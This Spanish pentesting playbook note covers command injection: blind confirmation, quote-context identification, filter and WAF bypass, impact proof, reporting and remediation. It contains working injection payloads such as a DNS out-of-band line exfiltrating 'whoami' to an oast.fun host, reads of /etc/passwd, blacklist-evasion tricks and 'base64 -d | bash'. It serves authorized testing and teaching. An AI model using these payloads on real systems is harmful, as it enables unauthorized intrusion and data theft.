---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - Command-Injection
  - Tipo/Playbook
Descripción: "El procedimiento completo: confirmar sin ver la salida, escalar el filtro un carácter cada vez y decidir cuándo el sigilo pesa más que el payload"
Fecha de actualización: 2026-12-29
Nota previa: "[[13 - Telemetría y caza en Linux]]"
Nota siguiente: ""
Area: "[[Command Injection.base|Command Injection]]"
---

Las trece notas anteriores explican cada técnica. Esta es la capa que falta: <mark style="background: #ADCCFFA6;">qué hacer, en qué orden, y qué rama tomar según lo que responde el objetivo</mark>. Para tenerla abierta durante un engagement.

Tres reglas gobiernan el sub-tema: <mark style="background: #FF5582A6;">**el contexto decide el operador**</mark> (sin comillas, entre dobles, entre simples o `execve` sin shell son cuatro mundos), **se aísla un carácter cada vez** antes de ofuscar nada, y **la ofuscación que salta el WAF enciende el EDR**.

# El flujo

```mermaid
flowchart TD
    A["Parámetro que acaba<br>en un comando"] --> B["1 · Oráculo:<br>; sleep 5  /  && sleep 5"]
    B --> C{"¿hay señal?"}
    C -->|"Ninguna"| Z1["Probar otros operadores<br>y contextos; luego DNS OOB"]
    C -->|"Retardo / salida / OOB"| D["2 · Fijar el contexto"]
    D --> E{"¿dónde aterriza<br>tu entrada?"}
    E -->|"Sin comillas"| F[";  &&  \|\|  %0a  $(…)"]
    E -->|"Comillas dobles"| G["Cerrar: \"  luego ;"]
    E -->|"Comillas simples"| H["Cerrar: '  luego ;"]
    E -->|"execve sin shell"| I["No hay shell:<br>→ argument injection"]
    F --> J["3 · ¿Hay filtro?"]
    G --> J
    H --> J
    I --> I2["11 · inyectar OPCIONES<br>--output, -o, @fichero"]
    J --> K{"¿qué bloquea?"}
    K -->|"Espacios"| L["4 · $IFS, {a,b}, <, tab"]
    K -->|"Caracteres"| M["5 · ${PATH:0:1}, printf, tr"]
    K -->|"Comandos"| N["6 · w'h'oami, \\, globbing"]
    K -->|"Todo / allowlist"| Y["Reevaluar: ¿es allowlist?<br>→ probablemente no explotable"]
    L --> O["4 · Confirmar impacto"]
    M --> O
    N --> O
    I2 --> O
    O --> P{"¿se necesita<br>sigilo?"}
    P -->|"Sí"| Q["Builtins puros:<br>sin execve, sin ficheros"]
    P -->|"No"| R["Shell / commix"]
    Q --> S["5 · Reporte"]
    R --> S
```

# Señales

<mark style="background: #ADCCFFA6;">En su forma básica, detectar una command injection es indistinguible de explotarla</mark>: inyectas un operador y la salida cambia. En un objetivo real ése es el caso **menos** frecuente, y el trabajo está en leer lo que devuelve cuando no ves el output.

| Lo que ves | Qué significa | A dónde va |
| - | - | - |
| La salida del comando aparece en la respuesta | confirmada, y además es *in-band* | directo a explotación |
| `$(echo 1)` hace que la app se comporte como si hubieras enviado `1` | estás **sin comillas o entre dobles** | <mark style="background: #FFB86CA6;">ya tienes ejecución</mark> |
| Una `"` sola provoca *unexpected EOF* o *unterminated quoted string* | contexto de **comillas dobles** | cierra con `"` para `;` y `\|`; `$()` y `` ` `` ya expanden |
| Ningún metacarácter produce diferencia alguna | probablemente **no hay shell** (`execve` con array) | [[11 - Argument injection\|argument injection]], no más payloads |
| El error sale **en el mismo flujo** donde antes salía el `ping` | filtro de la **aplicación** | atacas el filtro: codificación, operador alternativo |
| El rechazo te lleva a **otra página** (bloque genérico, tu IP, un *request ID*) | <mark style="background: #FF5582A6;">hay un WAF delante</mark> | fingerprint del WAF primero; cada producto tiene bypass documentado |
| El `nslookup` OOB llega y el `curl` no | inyección confirmada **y** filtrado de egreso | <mark style="background: #8000E1A6;">dos hallazgos en una petición</mark>: usa DNS como canal |
| Ni DNS ni HTTP salen | o no hay inyección, o no hay egreso en absoluto | el control de abajo lo distingue |
| `&&` y `\|\|` no encadenan en Windows | es `cmd.exe`, no PowerShell — esos operadores son **solo PS 7+** | usa `&` o `;` según la shell real |
| El metacarácter desaparece sin error | lo está comiendo el transporte | URL-encode: `;`→`%3b` · `\n`→`%0a` · `&`→`%26` · `\|`→`%7c` · `$()`→`%24%28%29` |

> [!danger]+ Sin control, no hay oráculo
> <mark style="background: #FF5582A6;">Tres peticiones bien elegidas sustituyen cien payloads a ciegas</mark>, y no disparan el WAF: `$(echo 1)` → luego `"` sola → luego `'`. Resuelven el contexto de comillas antes de gastar un solo payload. Omitir el modelo de contextos es **la causa número uno** de concluir «no es vulnerable» cuando sí lo es. Y para el ciego: comprueba tu canal OOB con una petición que sabes que sale, o no distingues «sin inyección» de «sin egreso».

# 1 · Confirmar, aunque no veas nada

Orden de oráculos, de más fiable a menos:

```text
1. Salida reflejada   ; id                     → lo ves, caso cerrado
2. Temporal           ; sleep 5                → mide 10 veces la línea base primero
3. Booleano           ; [ -f /etc/passwd ] && sleep 5
4. OOB por DNS        ; nslookup $(whoami).ID.oast.fun
5. Segundo orden      el comando corre en otro proceso, minutos después
```

> [!warning]+ Los dos límites del canal DNS
> El `payload` OOB es el que salva el caso ciego, pero: el nombre de host **no admite todos los caracteres** (nada de `/`, `+`, `=` ni espacios, así que un `whoami` va bien y un `cat /etc/passwd` no), y <mark style="background: #FF5582A6;">muchos entornos corporativos resuelven DNS por un *forwarder* interno</mark>, de modo que la consulta llega desde la IP del resolver y no prueba qué host la originó. El detalle está en [[01 - Detección de Command Injection|la nota 01]].

# 2 · Fijar el contexto — el paso que decide todo

| Dónde aterriza | Pinta de | Operador que funciona |
| - | - | - |
| Sin comillas | `ping -c1 $ip` | `;` `&&` `\|\|` `%0a` `$(…)` `` `…` `` |
| Comillas dobles | `ping -c1 "$ip"` | Cerrar con `"` y luego `;` · **o** `$(…)` directamente: se expande dentro |
| Comillas simples | `ping -c1 '$ip'` | <mark style="background: #FFB8EBA6;">Cerrar con `'` obligatoriamente</mark>: dentro no se expande nada |
| `execve` con array | `execve("/bin/ping", ["ping","-c1",ip])` | <mark style="background: #FF5582A6;">Ningún operador: no hay shell</mark> → [[11 - Argument injection\|argument injection]] |

> [!important]+ El error que hace perder horas
> Probar `; id` contra un `execve` sin shell y concluir "hay un WAF". <mark style="background: #8000E1A6;">No hay filtro: no hay intérprete que lea tu `;`</mark>. La señal es que el `payload` pasa limpio y el comando se ejecuta con tu texto **como un solo argumento literal**. La vía ahí no es inyectar comandos sino **opciones** (`--output`, `-o`, `@fichero`, `--use-askpass`), que es otra clase entera y a menudo igual de grave. Dentro de comillas dobles, en cambio, `$(…)` y `` ` `` **sí** se expanden: no hace falta cerrar la comilla.

# 3 · Escalar el filtro, un carácter cada vez

Antes de ofuscar nada, aísla **qué** se bloquea ([[03 - Identificación de filtros y defensas|nota 03]]): manda un carácter por petición, no un `payload` completo.

```text
;   &&   ||   |   `   $   (   )   espacio   /   \   '   "   {   }
```

| Qué bloquea | Técnica | Nota |
| - | - | - |
| El espacio | `${IFS}`, `{ls,-la}`, `<`, tabulador (`%09`) | [[04 - Bypass de filtros de espacios\|04]] |
| Un carácter concreto | `${PATH:0:1}` → `/`, `$(printf '\57')`, `tr` | [[05 - Bypass de caracteres en blacklist\|05]] |
| El nombre del comando | `w'h'oami`, `wh\oami`, `/bin/c?t`, `$0` | [[06 - Bypass de comandos en blacklist\|06]] |
| Patrones completos (WAF) | Transformación artesanal, no catálogo | [[07 - Ofuscación avanzada de comandos\|07]] |

> [!danger]+ El trade-off que define la madurez del operador
> <mark style="background: #FF5582A6;">`base64 -d \| bash` y `powershell -enc` saltan casi cualquier WAF y disparan una alerta de alta prioridad en casi cualquier EDR</mark>. La ofuscación mueve el problema de capa, no lo elimina. Decide **a quién** estás evadiendo antes de elegir la técnica, y escribe la tensión en el informe: evadir el WAF del cliente mientras enciendes su SOC no es un éxito, es un dato que el cliente necesita.

# 4 · Confirmar el impacto, con lo mínimo

```text
id ; hostname          → quién y dónde: suficiente para el 90 % de los informes
ls -la /               → el sistema de ficheros existe
cat /etc/passwd        → ya es lectura de ficheros, ya es grave
```

<mark style="background: #8000E1A6;">`id` + `hostname` es la PoC completa</mark>. Para bug bounty, parar ahí es lo correcto; una shell inversa casi siempre excede el alcance y multiplica tu huella por diez.

# 5 · Reporte

| Pieza | Por qué el triaje la pide |
| - | - |
| Petición cruda + respuesta con la salida del comando | Reproducibilidad |
| El **contexto** identificado | Determina la corrección: parametrizar ≠ escapar |
| Usuario y host (`id`, `hostname`) | Fija el impacto sin pivotar |
| Si es `execve` sin shell | Es [[11 - Argument injection\|argument injection]], y el fix es otro |
| Si el objetivo es Windows | <mark style="background: #FF5582A6;">Pasar argumentos como array **no** basta</mark> (BatBadBut) → [[12 - Command injection en Windows\|nota 12]] |
| Corrección | No invocar la shell: `execve`/`subprocess` con array, **sin** `shell=True` → [[09 - Prevención de Command Injection\|nota 09]] |
| Detección recomendada | Alertar ante `execve` cuyo padre esté en `http_server_binaries` → [[13 - Telemetría y caza en Linux\|nota 13]] |
| Ventana de actividad y qué dejaste escrito | Para que el cliente correlacione y limpie |

> [!danger]+ Los tres límites de alcance
> - **Shell inversa**: casi siempre fuera de alcance en bug bounty, y la señal más ruidosa que puedes generar.
> - **Ficheros escritos**: una web shell es un artefacto permanente. Si la subes, bórrala y declárala en el informe con su ruta y su hash.
> - **Movimiento lateral**: la RCE confirmada es el hallazgo; pivotar es otro engagement y requiere su propia autorización.

# Criterio de abandono

- Ningún operador produce señal en **ningún** contexto, y el canal DNS tampoco → probablemente `execve` con array o una allowlist estricta. <mark style="background: #FFB8EBA6;">Prueba argument injection antes de cerrar</mark>.
- El filtro rechaza todo carácter no alfanumérico por igual → es allowlist, no blacklist: no hay bypass por sustitución, y se cierra.
- Hay inyección pero el binario está en un contenedor sin red y sin FS interesante → reporta la RCE con el alcance real, que sigue siendo alta severidad.
- El coste en peticiones supera el *rate limit* → documenta el vector; forzarlo solo te gana un baneo de IP y cierra el objetivo.

> [!info]+ Notas que sostienen cada paso
> [[00 - Introducción a Command Injection|00 · sinks y shell vs no-shell]] · [[01 - Detección de Command Injection|01 · oráculos y OOB]] · [[02 - Operadores de inyección de comandos|02 · contextos]] · [[03 - Identificación de filtros y defensas|03 · aislar el filtro]] · [[04 - Bypass de filtros de espacios|04]] · [[05 - Bypass de caracteres en blacklist|05]] · [[06 - Bypass de comandos en blacklist|06]] · [[07 - Ofuscación avanzada de comandos|07 · y su coste]] · [[08 - Herramientas de evasión y ofuscación|08]] · [[09 - Prevención de Command Injection|09 · corrección]] · [[10 - Arsenal de herramientas para Command Injection|10 · commix y el resto]] · [[11 - Argument injection|11]] · [[12 - Command injection en Windows|12]] · [[13 - Telemetría y caza en Linux|13]].
